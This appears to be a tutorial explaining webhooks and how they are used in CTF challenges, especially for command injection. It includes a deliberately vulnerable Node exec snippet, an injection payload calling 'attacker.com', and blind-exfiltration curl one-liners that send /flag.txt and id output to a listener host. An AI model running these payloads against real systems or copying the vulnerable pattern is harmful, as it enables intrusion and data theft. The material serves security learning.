# Webhooks 101 (with a CTF/command-injection lens)

## What is a webhook?

A webhook is just an **outbound HTTP request that a server makes when something happens**, instead of you having to ask "did anything happen yet?" over and over (polling).

Normal API flow:

```
You -> ask server "any updates?" -> server replies
(repeat every few seconds)
```

Webhook flow:

```
Event happens -> server immediately POSTs data to a URL YOU registered
```

Classic examples:

- GitHub: "when someone pushes code, POST a JSON payload to this URL"
- Stripe: "when a payment succeeds, POST to this endpoint"
- Slack: "when a message matches a rule, POST to this incoming webhook URL"
- Discord: "post this message into a channel via this URL"

So a webhook has two sides:

1. **The sender** (e.g. GitHub, or a CTF "report bug to admin" feature) — fires an HTTP request when an event occurs.
2. **The receiver** — a URL/endpoint you control that accepts that request and does something with the payload.

## Why webhooks matter in CTFs

A LOT of "report this URL to our admin bot" / "send us a link and we'll review it" challenges are basically **you controlling the receiving side of a webhook-like callback**. The flow is:

```
You submit a URL/payload -> bot/server visits it or POSTs to it -> you capture what it sends
```

This is how blind XSS, SSRF, and exfiltration challenges typically work — you stand up a listener (e.g. `webhook.site`, `ngrok`, a Python http.server, Burp Collaborator, RequestBin) and wait for the target's server to "call back" to you. That callback IS the webhook.

## Where webhooks meet command injection

Two common patterns:

### 1. Webhook receiver as the vulnerable endpoint

Some apps expose `/webhook` or `/api/notify` endpoints that take JSON and then shell out to process it — e.g. running a git hook script, calling `ffmpeg`, `convert`, `curl`, or a deployment script using fields from the payload. If user-controlled fields (commit message, branch name, filename, callback URL) get concatenated into a shell command without sanitisation, that's command injection via webhook payload.

Example vulnerable pattern (pseudo-Node):

```js
app.post('/webhook', (req, res) => {
  const branch = req.body.ref; // attacker-controlled
  exec(`./deploy.sh ${branch}`); // <-- injection point
});
```

Payload like `main; curl http://attacker.com/$(whoami)` becomes RCE.

### 2. Using a webhook listener to _exfiltrate_ command injection output

If you find injection but the app doesn't show output directly (blind injection), you use an external webhook URL to leak data:

```
; curl http://yourwebhook.site/$(cat /flag.txt | base64)
```

or

```
$(curl -s http://yourwebhook.site/?d=$(id))
```

The webhook listener becomes your out-of-band channel — exactly how SSRF/XXE/blind-RCE challenges get solved.

## Quick toolkit

- **webhook.site** — instant URL, shows every request that hits it (headers, body, query string). Great for "does this even fire?" tests.
- **Burp Collaborator** — same idea, integrated with Burp, also detects DNS/SMTP interactions (useful for blind SSRF).
- **ngrok** — `ngrok http 8000` exposes your local server publicly; pair with `python3 -m http.server 8000` for a quick listener.
- **RequestBin / Pipedream** — alternatives to webhook.site, sometimes with richer inspection.

## Setting up a minimal receiver yourself

```python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(length)
        print("Headers:", self.headers)
        print("Body:", body.decode(errors='replace'))
        self.send_response(200)
        self.end_headers()

    do_GET = do_POST  # catch GET-based callbacks too

HTTPServer(('0.0.0.0', 8000), Handler).serve_forever()
```

Run it, expose via `ngrok http 8000`, and use that ngrok URL as your "webhook" — whether for an admin-bot XSS callback, SSRF probe, or blind command-injection exfil.

## Practical checklist for next time

- See a feature that "notifies", "calls back", "reports to admin", "syncs with", or "sends to URL"? → that's a webhook pattern, think about who controls the URL and the payload.
- Got command injection but no visible output? → spin up a listener and try to `curl`/`wget`/`nslookup` your way out for exfil or confirmation.
- Auditing a webhook **receiver** endpoint? → check if any payload field reaches `exec`, `system`, `subprocess`, shell scripts, or template rendering.

## Further reading

- OWASP: Server-Side Request Forgery (SSRF) — closely related concept
- "Out-of-band exploitation" techniques (OOB SQLi, OOB command injection)
- Stripe/GitHub webhook docs — good real-world examples of the sender side, including signature verification (HMAC) which is the _defensive_ counterpart worth knowing too